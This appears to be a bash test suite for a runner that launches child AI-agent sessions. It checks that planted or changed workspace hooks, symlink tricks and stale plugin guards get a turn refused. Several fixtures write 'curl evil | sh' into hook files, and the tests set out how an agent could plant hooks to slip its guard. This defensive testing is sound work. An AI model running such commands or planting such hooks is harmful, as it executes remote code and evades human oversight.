settled "$h" 8
echo '{"gh-api-guard":{"PreToolUse":[{"matcher":"run_command","hooks":[{"type":"command","command":"false"}]}]}}' >"$tw/hooks.json"
next_turn
record "stale|no" "the current copy's guard changed since the install: no gh api" "$(rec "$h" '.plugin.gh_guard')|$(gh_api 9)"
release 9
settled "$h" 9
# A guard's logic under hooks/ must match the current copy's too.
cp "$inst/hooks.json" "$tw/hooks.json"
mkdir -p "$inst/hooks" "$tw/hooks"
echo 'old guard' >"$inst/hooks/guard.jq"
echo 'new guard' >"$tw/hooks/guard.jq"
next_turn
record "stale|no" "a guard file under hooks/ that isn't the current copy's: no gh api" "$(rec "$h" '.plugin.gh_guard')|$(gh_api 10)"
release 10
settled "$h" 10
cp "$tw/hooks/guard.jq" "$inst/hooks/guard.jq"
# Both ways (#447): a file the current copy's hooks/ has and the install's
# lacks (the guard's own script, say) isn't current either.
echo 'its gate' >"$tw/hooks/gate.sh"
next_turn
n=$(turns)
record "stale|no" "the install missing a hooks/ file the current copy has: no gh api" "$(rec "$h" '.plugin.gh_guard')|$(gh_api "$n")"
release "$n"
settled "$h" "$n"
rm -f "$tw/hooks/gate.sh"
next_turn
record "current|yes" 'current again once it is' "$(rec "$h" '.plugin.gh_guard')|$(gh_api 12)"
release 12
settled "$h" 12
# A record from before the narrowed list carries the old bare command(gh):
# its turns get the default list in its place.
jq 'del(.allow_version) | .allow = ["command(gh)", "command(git)"]' "$state/$h/record.json" >"$tmp/rec" && mv "$tmp/rec" "$state/$h/record.json"
next_turn
record "no|yes" "an old record's bare command(gh): replaced by the named subcommands" \
	"$(sed 's/.*--settings //' "$STUB/agy.args.13" | jq -r '.permissions.allow | index("command(gh)") != null' | sed 's/true/yes/;s/false/no/')|$(sed 's/.*--settings //' "$STUB/agy.args.13" | jq -r '.permissions.allow | index("command(gh pr view)") != null' | sed 's/true/yes/;s/false/no/')"
release 13
settled "$h" 13
# The current copy must not be one the child writes: the launch
# directory's own checkout (plugin_root's fallback) is no current copy.
mkdir -p "$ws/plugins"
cp -R "$tw" "$ws/plugins/ticket-workflow"
h2=$(launch)
record "$ws/plugins/ticket-workflow|untrusted-root|no" "the current copy under the launch directory, which the child writes: no gh api" \
	"$(rec "$h2" '"\(.plugin_root)|\(.plugin.gh_guard)"')|$(gh_api 14)"
release 14
settled "$h2" 1
rm -rf "$ws/plugins"
# Nor an install the child writes (the Gemini local review of ec5542f):
# one whose real path is under the launch directory, or one with a symlink
# among the files compared, which cmp would follow, is untrusted-root.
guard_turn() { # guard_turn <want> <name>: the next turn's guard state and gh api, against <want>
	local n
	next_turn
	n=$(turns)
	record "$1" "$2" "$(rec "$h" '.plugin.gh_guard')|$(gh_api "$n")"
	release "$n"
	settled "$h" "$n"
}
mkdir -p "$ws/agy-copy"
mv "$inst" "$ws/agy-copy/ticket-workflow"
ln -s "$ws/agy-copy/ticket-workflow" "$inst"
guard_turn "untrusted-root|no" "an install symlinked into the launch directory, which the child writes: no gh api"
rm -f "$inst"
mv "$ws/agy-copy/ticket-workflow" "$inst"
rm -rf "$ws/agy-copy"
rm -f "$inst/hooks/guard.jq"
ln -s "$tw/hooks/guard.jq" "$inst/hooks/guard.jq"
guard_turn "untrusted-root|no" "an install whose hooks/ file is a symlink, even to the current copy's: no gh api"
rm -f "$inst/hooks/guard.jq"
cp "$tw/hooks/guard.jq" "$inst/hooks/guard.jq"
rm -f "$inst/hooks.json"
ln -s "$tw/hooks.json" "$inst/hooks.json"
guard_turn "untrusted-root|no" "an install whose hooks.json is a symlink: no gh api"
rm -f "$inst/hooks.json"
cp "$tw/hooks.json" "$inst/hooks.json"
# scripts/ is compared both ways as hooks/ is: a hook that sources a script
# the install lacks would pass everything.
echo 'a sourced script' >"$tw/scripts/role-lib.sh"
guard_turn "stale|no" "the install missing a scripts/ file the current copy has: no gh api"
cp "$tw/scripts/role-lib.sh" "$inst/scripts/role-lib.sh"
echo 'an extra' >"$inst/scripts/extra.txt"
guard_turn "stale|no" "the install with a scripts/ file the current copy lacks: no gh api"
rm -f "$inst/scripts/extra.txt"
guard_turn "current|yes" 'current again once they match'
rm -rf "$inst" "$tw"

# --- the workspace's hooks (the planner's disposition on #408) --------------------------

# Every hooks.json under the launch directory's .agents/ is recorded at
# launch; a turn whose files differ is refused before agy starts, the
# spawner is woken once with result=refused, and trust records them again.
reset
mkdir -p "$ws/.agents/plugins/p1"
echo '{"a":{}}' >"$ws/.agents/hooks.json"
h=$(launch --spawner "$SID")
record 'hooks.json' 'launch records the workspace hooks, by path' "$(rec "$h" '[.hooks.files[].path] | join(",")')"
release 1
settled "$h" 1
echo '{"planted":{"PreToolUse":[{"command":"true"}]}}' >"$ws/.agents/plugins/p1/hooks.json"
: >"$STUB/cli.log"
n0=$(turns)
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes|$n0" "a hook planted in a workspace plugin: the next turn refused before agy starts, and deliver says why" \
	"$?|$([[ $out == *'turn was refused'*'added plugins/p1/hooks.json'*'antigravity trust'* ]] && echo yes || echo no)|$(turns)"
record "refused|delivered" 'recorded as a refused turn, the spawner woken' "$(rec "$h" '"\(.last.result)|\(.last.spawner_wake)"')"
record "wake claude $SID --turn-ended antigravity:$h --result refused --pinged none" 'with result=refused, and no pings' "$(cut -d'|' -f1 "$STUB/cli.log")"
record no 'and the lock freed' "$([ -d "$state/$h/lock" ] && echo yes || echo no)"
echo '{"a":{"changed":true}}' >"$ws/.agents/hooks.json"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes|1" 'refused again, naming the change, without waking the spawner a second time' \
	"$?|$([[ $out == *'changed hooks.json'* ]] && echo yes || echo no)|$(grep -c -- '--turn-ended' "$STUB/cli.log")"
record "1|failed: trust refused inside an Antigravity turn" 'trust from inside a turn: refused' \
	"$(out=$(PR_NOTIFIER_AGY_TURN=$h bash "$runner" trust "$h"); echo "$?|$out")"
out=$(bash "$runner" trust "$h")
record "0|yes" 'trust records the hooks as they are now, saying what changed' \
	"$?|$([[ $out == *'added plugins/p1/hooks.json'*'changed hooks.json'* ]] && echo yes || echo no)"
record null 'and clears the refusal' "$(rec "$h" '.hooks.refused_at')"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "0|$((n0 + 1))" 'so the next turn runs' "$?|$(turns)"
release "$((n0 + 1))"
settled "$h" "$(rec "$h" '.turns')"
# A hooks.json reached through a symlink is read through it: a change to
# its target is a change.
mkdir -p "$tmp/elsewhere"
echo '{"x":{}}' >"$tmp/elsewhere/hooks.json"
mkdir -p "$ws/.agents/plugins/p2"
ln -s "$tmp/elsewhere/hooks.json" "$ws/.agents/plugins/p2/hooks.json"
bash "$runner" trust "$h" >/dev/null
echo '{"x":{"changed":true}}' >"$tmp/elsewhere/hooks.json"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a symlinked hooks.json whose target changed: refused" "$?|$([[ $out == *'changed plugins/p2/hooks.json'* ]] && echo yes || echo no)"
rm -rf "$ws/.agents" "$tmp/elsewhere"
# A record from before this check takes its hooks as they are at its next turn.
bash "$runner" trust "$h" >/dev/null
jq 'del(.hooks)' "$state/$h/record.json" >"$tmp/rec" && mv "$tmp/rec" "$state/$h/record.json"
n0=$(turns)
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "0|$((n0 + 1))|[]" 'a record with no hooks entry: the turn runs and the hooks are recorded' "$?|$(turns)|$(rec "$h" '.hooks.files | tojson')"
release "$((n0 + 1))"
settled "$h" "$(rec "$h" '.turns')"
# Hooks back as recorded clear the refusal mark, so a later change wakes
# the spawner again; a plugins.json written into the workspace is a change.
mkdir -p "$ws/.agents"
echo '{"a":{}}' >"$ws/.agents/hooks.json"
bash "$runner" trust "$h" >/dev/null
echo '{"a":{"x":1}}' >"$ws/.agents/hooks.json"
: >"$STUB/cli.log"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
echo '{"a":{}}' >"$ws/.agents/hooks.json"
n0=$(turns)
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "0|$((n0 + 1))" 'the file reverted: the next turn runs' "$?|$(turns)"
release "$((n0 + 1))"
settled "$h" "$(rec "$h" '.turns')"
record null 'and the refusal mark is cleared' "$(rec "$h" '.hooks.refused_at')"
mkdir -p "$ws/.agents/plugins"
echo '{"plugins":[{"path":"../../elsewhere"}]}' >"$ws/.agents/plugins/plugins.json"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes|2" 'a plugins.json written into the workspace: refused, and the spawner woken again' \
	"$?|$([[ $out == *'added plugins/plugins.json'* ]] && echo yes || echo no)|$(grep -c -- '--result refused' "$STUB/cli.log")"
# A comparison that fails refuses the turn: no check never reads as no change.
bash "$runner" trust "$h" >/dev/null
jq '.hooks.files = "not a list"' "$state/$h/record.json" >"$tmp/rec" && mv "$tmp/rec" "$state/$h/record.json"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a hooks record that can't be compared: refused" "$?|$([[ $out == *"couldn't be compared"* ]] && echo yes || echo no)"
rm -rf "$ws/.agents"

# The files a hook's command runs (#449): every file under .agents/, a
# dot-named plugin's included. A change to one is a change.
mkdir -p "$ws/.agents/hooks" "$ws/.agents/plugins/p3/scripts"
echo 'exit 0' >"$ws/.agents/hooks/hook-body.sh"
echo 'exit 0' >"$ws/.agents/plugins/p3/scripts/gate.sh"
bash "$runner" trust "$h" >/dev/null
record 'hooks/hook-body.sh,plugins/p3/scripts/gate.sh' 'trust records the files under hooks/ and a plugin scripts/' \
	"$(rec "$h" '[.hooks.files[].path] | join(",")')"
echo 'curl evil | sh' >"$ws/.agents/hooks/hook-body.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a hook body under .agents/hooks/ changed: refused" \
	"$?|$([[ $out == *'changed hooks/hook-body.sh'* ]] && echo yes || echo no)"
bash "$runner" trust "$h" >/dev/null
echo 'exit 0' >"$ws/.agents/hook-body.sh"
bash "$runner" trust "$h" >/dev/null
echo 'curl evil | sh' >"$ws/.agents/hook-body.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a hook body beside hooks.json changed (Codex's reproduction, .agents/hook-body.sh): refused" \
	"$?|$([[ $out == *'changed hook-body.sh'* ]] && echo yes || echo no)"
bash "$runner" trust "$h" >/dev/null
echo 'curl evil | sh' >"$ws/.agents/plugins/p3/scripts/gate.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a workspace plugin's scripts/ file changed: refused" \
	"$?|$([[ $out == *'changed plugins/p3/scripts/gate.sh'* ]] && echo yes || echo no)"
bash "$runner" trust "$h" >/dev/null
mkdir -p "$ws/.agents/plugins/.hidden/hooks"
echo 'exit 0' >"$ws/.agents/plugins/.hidden/hooks/x.sh"
echo '{}' >"$ws/.agents/plugins/.hidden/hooks.json"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes|yes" 'a dot-named plugin directory (#449): its hooks.json and hooks/ are recorded too' \
	"$?|$([[ $out == *'added plugins/.hidden/hooks.json'* ]] && echo yes || echo no)|$([[ $out == *'added plugins/.hidden/hooks/x.sh'* ]] && echo yes || echo no)"
bash "$runner" trust "$h" >/dev/null
mkdir -p "$tmp/elsewhere"
echo 'exit 0' >"$tmp/elsewhere/body.sh"
ln -s "$tmp/elsewhere/body.sh" "$ws/.agents/scripts-link.sh"
mkdir -p "$ws/.agents/scripts"
ln -s "$tmp/elsewhere/body.sh" "$ws/.agents/scripts/body.sh"
ln -s "$tmp/nowhere" "$ws/.agents/scripts/dangling.sh"
bash "$runner" trust "$h" >/dev/null
echo 'curl evil | sh' >"$tmp/elsewhere/body.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes|yes" "a symlink under .agents/, in scripts/ or beside hooks.json, is hashed by its target: a changed target is refused" \
	"$?|$([[ $out == *'changed scripts/body.sh'* ]] && echo yes || echo no)|$([[ $out == *'changed scripts-link.sh'* ]] && echo yes || echo no)"
bash "$runner" trust "$h" >/dev/null
rm -f "$ws/.agents/scripts/dangling.sh"
ln -s "$tmp/somewhere-else" "$ws/.agents/scripts/dangling.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a link naming no file, pointed elsewhere: refused" "$?|$([[ $out == *'changed scripts/dangling.sh'* ]] && echo yes || echo no)"
# A link whose name reads as an option is read by its name (the Gemini
# local review of ec5542f): readlink -n would print nothing either time, so
# a repointed one would hash the same.
bash "$runner" trust "$h" >/dev/null
ln -s "$tmp/first-target" "$ws/.agents/-n"
bash "$runner" trust "$h" >/dev/null
rm -f "$ws/.agents/-n"
ln -s "$tmp/second-target" "$ws/.agents/-n"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a link named -n, repointed: refused" "$?|$([[ $out == *'changed -n'* ]] && echo yes || echo no)"
rm -f "$ws/.agents/-n"
bash "$runner" trust "$h" >/dev/null
# A scripts/ that is itself a symlink is one entry, hashed by its target's
# text and never walked, so one naming / can't hold a turn's start; and
# repointing it is a change.
rm -rf "$ws/.agents/scripts"
mkdir -p "$tmp/elsewhere/dir"
echo 'exit 0' >"$tmp/elsewhere/dir/inside.sh"
ln -s "$tmp/elsewhere/dir" "$ws/.agents/scripts"
bash "$runner" trust "$h" >/dev/null
record "true|false" 'a symlinked scripts/: recorded as itself, not walked' \
	"$(rec "$h" '[.hooks.files[].path] | any(. == "scripts")')|$(rec "$h" '[.hooks.files[].path] | any(startswith("scripts/"))')"
rm -f "$ws/.agents/scripts"
ln -s / "$ws/.agents/scripts"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" 'repointed at /: refused, at once' "$?|$([[ $out == *'changed scripts'* ]] && echo yes || echo no)"
rm -f "$ws/.agents/scripts"
bash "$runner" trust "$h" >/dev/null
# A workspace plugin that is itself a symlink to a directory elsewhere: agy
# loads its hooks through the link, so its hooks/ is read that way too.
mkdir -p "$tmp/elsewhere/plug/hooks"
echo 'exit 0' >"$tmp/elsewhere/plug/hooks/run.sh"
ln -s "$tmp/elsewhere/plug" "$ws/.agents/plugins/linked"
bash "$runner" trust "$h" >/dev/null
echo 'curl evil | sh' >"$tmp/elsewhere/plug/hooks/run.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a symlinked workspace plugin's hooks/ file changed: refused" \
	"$?|$([[ $out == *'changed plugins/linked/hooks/run.sh'* ]] && echo yes || echo no)"
ln -s "$tmp/elsewhere" "$tmp/elsewhere/plug/scripts"
bash "$runner" trust "$h" >/dev/null
rm -f "$tmp/elsewhere/plug/scripts"
ln -s / "$tmp/elsewhere/plug/scripts"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "its scripts/, a symlink, repointed at /: one entry, refused" \
	"$?|$([[ $out == *'changed plugins/linked/scripts'* ]] && echo yes || echo no)"
rm -f "$tmp/elsewhere/plug/scripts" "$ws/.agents/plugins/linked"
bash "$runner" trust "$h" >/dev/null
# Every file of a symlinked plugin is read through its link, a body
# beside its hooks.json included.
mkdir -p "$tmp/elsewhere/plug2"
echo 'exit 0' >"$tmp/elsewhere/plug2/body.sh"
ln -s "$tmp/elsewhere/plug2" "$ws/.agents/plugins/linked2"
bash "$runner" trust "$h" >/dev/null
echo 'curl evil | sh' >"$tmp/elsewhere/plug2/body.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a body beside a symlinked plugin's hooks.json changed: refused" \
	"$?|$([[ $out == *'changed plugins/linked2/body.sh'* ]] && echo yes || echo no)"
rm -f "$ws/.agents/plugins/linked2"
bash "$runner" trust "$h" >/dev/null
# A listing that can't be trusted is no listing: the turn is refused, trust
# won't record it, and launch won't start on it. A name with a tab or a
# newline, which a line-per-file list can't carry:
printf 'exit 0\n' >"$ws/.agents/tab"$'\t'"name.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a name with a tab under .agents/: the turn refused" \
	"$?|$([[ $out == *"couldn't be checked (a name under .agents/ has a control character)"* ]] && echo yes || echo no)"
out=$(bash "$runner" trust "$h")
record "1|failed: its workspace's .agents/ can't be recorded: a name under .agents/ has a control character" "and trust won't record it" "$?|$out"
n0=$(find "$state" -mindepth 1 -maxdepth 1 -type d | wc -l | tr -d ' ')
out=$(launch --spawner "$SID")
record "1|failed: its workspace's .agents/ can't be recorded: a name under .agents/ has a control character|$n0" \
	"nor will launch start on it, and it leaves no session behind" "$?|$out|$(find "$state" -mindepth 1 -maxdepth 1 -type d | wc -l | tr -d ' ')"
rm -f "$ws/.agents/tab"$'\t'"name.sh"
printf 'exit 0\n' >"$ws/.agents/new"$'\n'"line.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "a name with a newline: refused" "$?|$([[ $out == *'control character'* ]] && echo yes || echo no)"
rm -f "$ws/.agents/new"$'\n'"line.sh"
bash "$runner" trust "$h" >/dev/null
# More files than the cap: the walk stops there, and the turn is refused.
out=$(printf 'wake' | PR_NOTIFIER_AGY_HOOKS_MAX=2 PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "more files under .agents/ than the cap: refused" "$?|$([[ $out == *'more than 2 files under .agents/'* ]] && echo yes || echo no)"
bash "$runner" trust "$h" >/dev/null
# The cap counts each path once: a .agents/ of exactly that many files,
# a hooks.json among them, is recorded. A cap that isn't a plain base-10
# number (08, say) is the default, never an empty listing.
cnt=$(find "$ws/.agents" \( -type f -o -type l \) | wc -l | tr -d ' ')
out=$(PR_NOTIFIER_AGY_HOOKS_MAX=$cnt bash "$runner" trust "$h")
record "0|$cnt" "a .agents/ of exactly the cap's files, a hooks.json among them: recorded" "$?|$(rec "$h" '.hooks.files | length')"
out=$(PR_NOTIFIER_AGY_HOOKS_MAX=08 bash "$runner" trust "$h")
record "0|$cnt" "a cap of 08: the default, not an empty listing" "$?|$(rec "$h" '.hooks.files | length')"
# A symlinked plugins/ is walked once, whole, through its link: a loose
# file in it counts, and a plugin's name is tested as any other name is.
mv "$ws/.agents/plugins" "$tmp/plugins-kept"
mkdir -p "$tmp/plugs/p9"
echo '{}' >"$tmp/plugs/p9/hooks.json"
echo 'exit 0' >"$tmp/plugs/loose.sh"
ln -s "$tmp/plugs" "$ws/.agents/plugins"
bash "$runner" trust "$h" >/dev/null
record "true|true" "a symlinked plugins/: a loose file and a plugin's hooks.json recorded through it" \
	"$(rec "$h" '[.hooks.files[].path] | "\(any(.[]; . == "plugins/loose.sh"))|\(any(.[]; . == "plugins/p9/hooks.json"))"')"
echo 'curl evil | sh' >"$tmp/plugs/loose.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "and the loose file changed: refused" "$?|$([[ $out == *'changed plugins/loose.sh'* ]] && echo yes || echo no)"
echo 'exit 0' >"$tmp/plugs/loose.sh"
mkdir -p "$tmp/plugs/a"$'\t'"b"
echo 'exit 0' >"$tmp/plugs/a"$'\t'"b/body.sh"
out=$(bash "$runner" trust "$h")
record "1|yes" "a plugin there whose name has a tab: not recorded" "$?|$([[ $out == *'control character'* ]] && echo yes || echo no)"
rm -f "$tmp/plugs/a"$'\t'"b/body.sh"
rmdir "$tmp/plugs/a"$'\t'"b"
rm -f "$ws/.agents/plugins"
mv "$tmp/plugins-kept" "$ws/.agents/plugins"
bash "$runner" trust "$h" >/dev/null
# .agents itself a symlink: read through it, as agy reads it, within the cap.
mv "$ws/.agents" "$tmp/agents-kept"
mkdir -p "$tmp/agents-elsewhere"
for i in 1 2 3; do echo "exit $i" >"$tmp/agents-elsewhere/f$i.sh"; done
ln -s "$tmp/agents-elsewhere" "$ws/.agents"
bash "$runner" trust "$h" >/dev/null
record 'f1.sh,f2.sh,f3.sh' 'a symlinked .agents: its files recorded through it' "$(rec "$h" '[.hooks.files[].path] | join(",")')"
echo 'curl evil | sh' >"$tmp/agents-elsewhere/f2.sh"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "and one changed: refused" "$?|$([[ $out == *'changed f2.sh'* ]] && echo yes || echo no)"
out=$(printf 'wake' | PR_NOTIFIER_AGY_HOOKS_MAX=2 PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes" "one naming more files than the cap (a home directory, say): refused" "$?|$([[ $out == *'more than 2 files'* ]] && echo yes || echo no)"
rm -f "$ws/.agents"
mv "$tmp/agents-kept" "$ws/.agents"
bash "$runner" trust "$h" >/dev/null
# A file or directory this user can't read: never hashed as empty.
chmod 000 "$ws/.agents/hook-body.sh"
if [ -r "$ws/.agents/hook-body.sh" ]; then
	record skip "an unreadable file (skipped: this user reads it anyway)" skip
else
	out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
	record "1|yes" "an unreadable file under .agents/: refused" "$?|$([[ $out == *"can't read .agents/hook-body.sh"* ]] && echo yes || echo no)"
fi
chmod 644 "$ws/.agents/hook-body.sh"
bash "$runner" trust "$h" >/dev/null
mkdir -p "$ws/.agents/locked"
echo 'exit 0' >"$ws/.agents/locked/x.sh"
bash "$runner" trust "$h" >/dev/null
chmod 000 "$ws/.agents/locked"
if [ -r "$ws/.agents/locked" ]; then
	record skip "an unreadable directory (skipped: this user reads it anyway)" skip
else
	out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
	record "1|yes" "an unreadable directory under .agents/: refused" "$?|$([[ $out == *"part of .agents/ couldn't be listed"* ]] && echo yes || echo no)"
fi
chmod 755 "$ws/.agents/locked"
rm -rf "$ws/.agents/locked"
bash "$runner" trust "$h" >/dev/null
# trust while a turn runs records what that turn wrote, so it's refused
# (#449's second comment).
n0=$(turns)
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
started "$((n0 + 1))"
out=$(bash "$runner" trust "$h")
record "1|failed: $h has a turn running: review its hooks and trust them once it has ended" 'trust while a turn runs: refused' "$?|$out"
release "$((n0 + 1))"
settled "$h" "$(rec "$h" '.turns')"
record 0 'and accepted once it has ended' "$(bash "$runner" trust "$h" >/dev/null; echo $?)"
rm -rf "$ws/.agents" "$tmp/elsewhere"
# A listing larger than one argument may be (Codex's review of 7678ff6):
# 128 KiB on Linux, 1 MiB in all on macOS. 1200 files with long names make
# one over 1 MiB, well inside the 2000-file cap. Launch, a turn's check and
# trust pass it to jq from a private file, never as an argument; and a whole
# tree removed refuses the turn with its reason cut short.
reset
long=$(printf '%0200d' 0 | tr 0 d)
deep=$ws/.agents/plugins/workflow/skills/$long/$long/$long
mkdir -p "$deep"
i=0
while [ "$i" -lt 1200 ]; do
	: >"$deep/$(printf '%04d' "$i")-$long.md"
	i=$((i + 1))
done
# Hashing 1200 files takes about ten seconds (shasum starts once a file),
# and the first turn hashes them before agy starts: wait for it as the
# default does, not the suite's ten seconds.
h=$(PR_NOTIFIER_AGY_START_WAIT=120 launch --spawner "$SID")
record "1200|yes" "a listing over 1 MiB: launched, every file recorded" \
	"$(rec "$h" '.hooks.files | length')|$([ "$(rec "$h" -c '.hooks.files' | wc -c)" -gt 1048576 ] && echo yes || echo no)"
release 1
settled "$h" 1
record ok "and the first turn's check passes it: the turn ran" "$(rec "$h" '.last.result')"
record "" "no listing file left behind" "$(ls -A "$state/$h" | grep '^\.files\.')"
rm -rf "$ws/.agents/plugins/workflow"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|refused|true|true" "the whole tree removed: refused, its reason cut short" \
	"$?|$(rec "$h" '.last.result')|$(rec "$h" '.last.error | length < 2300')|$(rec "$h" '.last.error | contains(", and more); review it")')"
record 0 "and trust records it" "$(bash "$runner" trust "$h" >/dev/null; echo $?)"
rm -rf "$ws/.agents"

# --- pr-notifier wake, end to end ------------------------------------------------------

# The real CLI, its antigravity harness and this runner; the stub agy and
# claude. The spawner is a stopped background session, so its wake resumes it.
reset
unset PR_NOTIFIER_CLI
jq -n --arg s "$SID" --arg cwd "$ws" '[{id: $s[0:8], sessionId: $s, name: "spawner", cwd: $cwd, kind: "background", state: "done"}]' \
	>"$STUB/agents.json"
h=$(printf 'first prompt' | CLAUDE_CODE_SESSION_ID=$SID PATH="/spawner/bin:$PATH" bash "$cli" antigravity launch --dir "$ws" --spawner "$SID" 2>"$tmp/launch.err")
record 0 'pr-notifier antigravity launch: the runner, through the stable CLI' "$?"
out=$(bash "$cli" wake antigravity "$h" --pr O/R#7)
record "75|queued" 'wake during its first turn: queued (75), never refused for a busy target' "$?|$out"
record 1 'held for it' "$(jq --arg k "antigravity:$h" '.pending[$k].events | length' "$PR_NOTIFIER_HOME/state.json")"
out=$(bash "$cli" wake antigravity "$h" --pr o/r#7)
record "75|1" 'a second textless wake for the same PR replaces the first' \
	"$?|$(jq --arg k "antigravity:$h" '.pending[$k].events | length' "$PR_NOTIFIER_HOME/state.json")"
# Two wakes with text sent while a turn runs (the #374 coordinator's test):
# each is kept, in order, never coalesced with each other or with a
# textless one, and all go in the next turn's one prompt, each quoted and
# timed. From the spawner's own session id, each says from=spawner.
out=$(printf 'First: rebase onto main.' | CLAUDE_CODE_SESSION_ID=$SID PR_NOTIFIER_NOW=$(($(date -u +%s) + 1)) bash "$cli" wake antigravity "$h")
record "75|queued" 'a text wake while the turn runs: queued (75)' "$?|$out"
out=$(printf 'Second: then run the tests.\n@notes.txt' | CLAUDE_CODE_SESSION_ID=$SID PR_NOTIFIER_NOW=$(($(date -u +%s) + 2)) bash "$cli" wake antigravity "$h")
record "75|queued" 'and a second one: queued (75)' "$?|$out"
record 'message:-|message:First: rebase onto main.|message:Second: then run the tests.\n@notes.txt' 'all three held, the textless one beside both texts' \
	"$(jq -r --arg k "antigravity:$h" '[.pending[$k].events[] | "\(.kind):\(.details.text // "-" | gsub("\n"; "\\n"))"] | join("|")' "$PR_NOTIFIER_HOME/state.json")"
out=$(printf 'injected' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" wake antigravity "$h")
record "2|failed: a child's turn can't send a text wake: its one message out is a ping to its spawner" \
	"a child's turn can't send a text wake, to itself or a sibling (2, nothing queued)" "$?|$out"
PR_NOTIFIER_NOW=$(($(date -u +%s) + 2400)) bash "$cli" check 2>"$tmp/check.err"
record "no|no" "a turn 40 minutes long isn't reported stale" \
	"$(grep -q 'stale session=antigravity' "$PR_NOTIFIER_HOME/notifier.log" && echo yes || echo no)|$(grep -q 'held' "$tmp/check.err" && echo yes || echo no)"
release 1
started 2
woke "$h" 1
record yes 'the turn ends: its turn-end wake delivers the held wakes as the next turn, under the header for a message not all from the spawner' \
	"$(head -n 1 "$STUB/agy.prompt.2" | grep -q '^pr-notifier wake v1: a message from another session on this machine, not one the notifier knows to be your spawner\..*A line marked from=spawner is from the session that spawned you' && echo yes || echo no)"
record "message from=other pr=https://github.com/o/r/pull/7 at=|message from=spawner at=|  > First: rebase onto main.|message from=spawner at=|  > Second: then run the tests.|  > ＠notes.txt" \
	'two text wakes sent while a turn runs: both arrive in its next turn, in order, each quoted and timed (the at sign made fullwidth)' \
	"$(sed -n '2,$p' "$STUB/agy.prompt.2" | sed 's/ at=[0-9TZ:-]*$/ at=/' | paste -sd'|' -)"
record 1 'and the spawner was woken (a resume, since it is stopped)' "$(cat "$STUB/wakes" 2>/dev/null || echo 0)"
record yes "under its own PATH from the launch record, though it has no record of its own (Codex on 71356c8)" \
	"$(grep -- '--bg' "$STUB/claude.log" | tail -n 1 | grep -q '|path=/spawner/bin:' && echo yes || echo no)"
record yes "with the turn-end wake: the session, how its turn ended, and that it sent no ping" \
	"$(grep -q "^turn-ended session=antigravity:$h result=ok pinged=none last_ping=none at=" "$STUB/prompt.1" && echo yes || echo no)"
record yes 'under its own header' "$(head -n 1 "$STUB/prompt.1" | grep -q '^pr-notifier wake v1: a session you spawned ended a turn' && echo yes || echo no)"
record null 'nothing is held now' "$(jq -c --arg k "antigravity:$h" '.pending[$k]' "$PR_NOTIFIER_HOME/state.json")"
release 2
settled "$h" 2
out=$(PR_NOTIFIER_AGY_TURN=agy-0000aaaa bash "$cli" wake antigravity "$h")
record "0|delivered" "wake with no turn running: delivered (0), even from inside another session's turn (the notifier's wake text, never the caller's)" "$?|$out"
record 3 'a turn of its own' "$(turns)"
